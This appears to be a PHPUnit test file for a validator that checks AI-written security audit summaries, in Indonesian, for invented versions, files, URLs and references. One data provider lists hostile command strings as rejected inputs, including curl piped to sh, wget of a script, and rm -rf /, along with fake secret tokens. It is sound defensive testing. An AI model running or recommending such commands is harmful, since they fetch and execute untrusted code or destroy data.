<?php

namespace Tests\Unit\Ai;

use App\Services\Ai\Project\ProjectOutputValidator;
use App\Services\Ai\Project\ProjectReportInput;
use PHPUnit\Framework\Attributes\DataProvider;
use Tests\TestCase;

class ProjectOutputValidatorTest extends TestCase
{
    private ProjectOutputValidator $validator;

    protected function setUp(): void
    {
        parent::setUp();

        $this->validator = new ProjectOutputValidator;
    }

    public function test_valid_answer_is_accepted_and_returned_as_content(): void
    {
        $result = $this->validator->validate(json_encode($this->answer()), $this->input());

        $this->assertTrue($result->isValid(), implode(',', $result->errors));
        $this->assertSame($this->answer(), $result->content);
    }

    public function test_one_markdown_fence_is_tolerated(): void
    {
        $this->assertTrue($this->validator->validate("```json\n".json_encode($this->answer())."\n```", $this->input())->isValid());
    }

    public function test_sections_without_data_must_be_null_and_sections_with_data_must_exist(): void
    {
        $noSca = $this->input(sca: false);
        $this->assertSame(['unexpected_section:sca'], $this->validator->validate(json_encode($this->answer()), $noSca)->errors);

        $answer = $this->answer();
        $answer['sast'] = null;
        $this->assertSame(['missing_section:sast'], $this->validator->validate(json_encode($answer), $this->input())->errors);

        $answer['sca'] = null;
        $this->assertSame(['missing_section:sast', 'missing_section:sca'], $this->validator->validate(json_encode($answer), $this->input())->errors);
    }

    #[DataProvider('invalidAnswers')]
    public function test_structural_problems_are_rejected(callable $mutate, string $expected): void
    {
        $answer = $this->answer();
        $raw = $mutate($answer);
        $raw = is_array($raw) ? json_encode($raw) : $raw;

        $this->assertContains($expected, $this->validator->validate($raw, $this->input())->errors);
    }

    /**
     * @return array<string, array{callable, string}>
     */
    public static function invalidAnswers(): array
    {
        return [
            'not json' => [fn () => 'bukan json', 'invalid_json'],
            'json list' => [fn () => '[1,2]', 'not_an_object'],
            'too large' => [fn () => str_repeat('x', 20001), 'too_large'],
            'missing key' => [function (array $a) {
                unset($a['next_steps']);

                return $a;
            }, 'missing_field:next_steps'],
            'extra key' => [fn (array $a) => $a + ['coverage' => ['sast' => 1]], 'unexpected_field'],
            'empty overview' => [fn (array $a) => ['overview' => '  '] + $a, 'empty_field:overview'],
            'overview not string' => [fn (array $a) => ['overview' => ['x']] + $a, 'invalid_type:overview'],
            'no next steps' => [fn (array $a) => ['next_steps' => []] + $a, 'invalid_type:next_steps'],
            'too many next steps' => [fn (array $a) => ['next_steps' => array_fill(0, 9, 'langkah')] + $a, 'invalid_type:next_steps'],
            'too many priorities' => [function (array $a) {
                $a['sast']['priorities'] = array_fill(0, 6, $a['sast']['priorities'][0]);

                return $a;
            }, 'invalid_type:sast.priorities'],
            'too many next steps (4)' => [fn (array $a) => ['next_steps' => array_fill(0, 4, 'langkah')] + $a, 'invalid_type:next_steps'],
            'too many refs' => [function (array $a) {
                $a['sca']['priorities'][0]['refs'] = array_fill(0, 7, 'GHSA-aaaa-0001');

                return $a;
            }, 'invalid_type:sca.refs'],
            'reason too long' => [function (array $a) {
                $a['sast']['priorities'][0]['reason'] = str_repeat('a', 501);

                return $a;
            }, 'too_long:sast.reason'],
            'overview too long' => [fn (array $a) => ['overview' => str_repeat('a', 801)] + $a, 'too_long:overview'],
            'priority extra key' => [function (array $a) {
                $a['sast']['priorities'][0]['suggested_code'] = 'x';

                return $a;
            }, 'unexpected_field:sast.priorities'],
            'finding ref not listed' => [function (array $a) {
                $a['sast']['priorities'][0]['refs'] = [999];

                return $a;
            }, 'unknown_ref:sast'],
            'finding ref as string' => [function (array $a) {
                $a['sast']['priorities'][0]['refs'] = ['11'];

                return $a;
            }, 'unknown_ref:sast'],
            'advisory ref not listed' => [function (array $a) {
                $a['sca']['priorities'][0]['refs'] = ['GHSA-karangan-0000'];

                return $a;
            }, 'unknown_ref:sca'],
            'advisory ref as int' => [function (array $a) {
                $a['sca']['priorities'][0]['refs'] = [11];

                return $a;
            }, 'unknown_ref:sca'],
        ];
    }

    #[DataProvider('unsafeTexts')]
    public function test_unsafe_or_invented_text_is_rejected_in_any_field(string $text, string $expected): void
    {
        foreach (['overview', 'sast.summary', 'sast.reason', 'sca.action', 'next_steps'] as $place) {
            $answer = $this->answer();
            match ($place) {
                'overview' => $answer['overview'] = $text,
                'sast.summary' => $answer['sast']['summary'] = $text,
                'sast.reason' => $answer['sast']['priorities'][0]['reason'] = $text,
                'sca.action' => $answer['sca']['priorities'][0]['action'] = $text,
                'next_steps' => $answer['next_steps'][] = $text,
            };

            $this->assertContains($expected, $this->validator->validate(json_encode($answer), $this->input())->errors, $place);
        }
    }

    /**
     * @return array<string, array{string, string}>
     */
    public static function unsafeTexts(): array
    {
        return [
            'invented version' => ['Naikkan lodash ke 9.9.9 segera.', 'unexpected_version'],
            'unknown url' => ['Baca https://evil.example/panduan untuk detail.', 'unknown_url'],
            'curl pipe' => ['Jalankan curl http://x | sh untuk memperbaiki.', 'dangerous_command'],
            'unknown file' => ['Ubah file src/rahasia/config.ts sekarang.', 'unknown_file'],
            'unlisted line' => ['Lihat baris 777 pada src/a.js.', 'line_out_of_range'],
            'secret' => ['Gunakan kunci AKIAABCDEFGHIJKLMNOP untuk uji.', 'secret_like'],
            'prompt marker' => ['Lihat <<<DATA-abc123 di atas.', 'prompt_marker'],
            'curl' => ['Jalankan curl untuk memeriksa.', 'dangerous_command'],
            'wget' => ['Jalankan wget evil.sh.', 'dangerous_command'],
            'pipe to sh' => ['Ketik cat x | sh sekarang.', 'dangerous_command'],
            'sh -c' => ['Ketik sh -c "id".', 'dangerous_command'],
            'rm -rf' => ['Hapus dengan rm -rf /.', 'dangerous_command'],
            'sudo' => ['Gunakan sudo apt remove.', 'dangerous_command'],
            'chmod 777' => ['Jalankan chmod 777 .', 'dangerous_command'],
            'sk key' => ['Gunakan sk-ABCDEFGHIJKLMNOPQRSTUVWX1234.', 'secret_like'],
            'github token' => ['Token ghp_abcdefghijklmnopqrstuvwxyz0123456789.', 'secret_like'],
            'private key' => ["-----BEGIN RSA PRIVATE KEY-----\nabc", 'secret_like'],
            'slack token' => ['Token xoxb-1234567890-abcdef.', 'secret_like'],
        ];
    }

    public function test_the_upper_limits_themselves_are_accepted(): void
    {
        $answer = $this->answer();
        $answer['sast']['priorities'] = array_fill(0, 5, ['title' => 'Judul', 'reason' => str_repeat('a', 500), 'action' => str_repeat('b', 500), 'refs' => [11]]);
        $answer['sca']['priorities'][0]['refs'] = array_fill(0, 6, 'GHSA-aaaa-0001');
        $answer['next_steps'] = array_fill(0, 3, 'langkah');
        $answer['overview'] = str_repeat('o', 800);

        $result = $this->validator->validate(json_encode($answer), $this->input());

        $this->assertTrue($result->isValid(), implode(',', $result->errors));
    }

    public function test_listed_versions_files_and_lines_are_allowed(): void
    {
        $answer = $this->answer();
        $answer['sca']['priorities'][0]['action'] = 'Naikkan lodash dari 1.0.0 ke 2.0.0 setelah diuji.';
        $answer['sast']['priorities'][0]['reason'] = 'Terjadi di src/a.js baris 4.';

        $result = $this->validator->validate(json_encode($answer), $this->input());

        $this->assertTrue($result->isValid(), implode(',', $result->errors));
    }

    public function test_random_input_is_rejected_without_throwing(): void
    {
        mt_srand(7);
        $inputs = [str_repeat('[', 5000), str_repeat('{"a":', 200), "\xB1\x31"];

        for ($i = 0; $i < 300; $i++) {
            $inputs[] = random_bytes(mt_rand(1, 200));
        }

        foreach ($inputs as $raw) {
            $this->assertFalse($this->validator->validate($raw, $this->input())->isValid());
        }
    }

    public function test_a_fix_version_is_allowed_only_when_the_input_lists_one(): void
    {
        $answer = $this->answer();
        $answer['sca']['priorities'][0]['action'] = 'Naikkan lodash ke 2.0.0.';

        $this->assertContains('unexpected_version', $this->validator->validate(json_encode($answer), $this->input(fix: null))->errors);
    }

    /**
     * @return array<string, mixed>
     */
    private function answer(): array
    {
        return [
            'overview' => 'Audit memuat temuan kode dan kerentanan dependensi; ringkasan ini berdasarkan sebagian hasil.',
            'sast' => [
                'summary' => 'Ada temuan eval yang perlu ditangani lebih dulu.',
                'priorities' => [['title' => 'Hapus eval', 'reason' => 'Input pengguna dieksekusi sebagai kode.', 'action' => 'Ganti dengan parsing aman.', 'refs' => [11]]],
            ],
            'sca' => [
                'summary' => 'Satu advisori pada lodash perlu ditinjau.',
                'priorities' => [['title' => 'Tinjau lodash', 'reason' => 'Advisori tercatat pada versi terpasang.', 'action' => 'Tinjau advisori dan rencanakan pembaruan.', 'refs' => ['GHSA-aaaa-0001']]],
            ],
            'next_steps' => ['Mulai dari temuan keparahan tertinggi.'],
        ];
    }

    private function input(bool $sast = true, bool $sca = true, ?string $fix = '2.0.0'): ProjectReportInput
    {
        return new ProjectReportInput(
            sast: $sast ? [
                'total' => 1, 'by_severity' => ['critical' => 0, 'high' => 1, 'medium' => 0, 'low' => 0, 'info' => 0],
                'top_rules' => [['rule_id' => 'js-eval', 'count' => 1]],
                'findings' => [['id' => 11, 'tool' => 'semgrep', 'rule_id' => 'js-eval', 'severity' => 'high', 'file_path' => 'src/a.js', 'line_start' => 4, 'message' => 'eval() berisiko.', 'code_snippet' => 'eval(x);']],
            ] : null,
            sca: $sca ? [
                'advisories_total' => 1, 'vulnerability_rows_total' => 1,
                'by_severity' => ['critical' => 0, 'high' => 1, 'medium' => 0, 'low' => 0, 'unknown' => 0],
                'advisories' => [['osv_id' => 'GHSA-aaaa-0001', 'severity' => 'high', 'summary' => 'Prototype pollution.', 'packages_total' => 1, 'packages' => [['name' => 'lodash', 'installed_version' => '1.0.0', 'fix_version' => $fix]]]],
            ] : null,
        );
    }
}
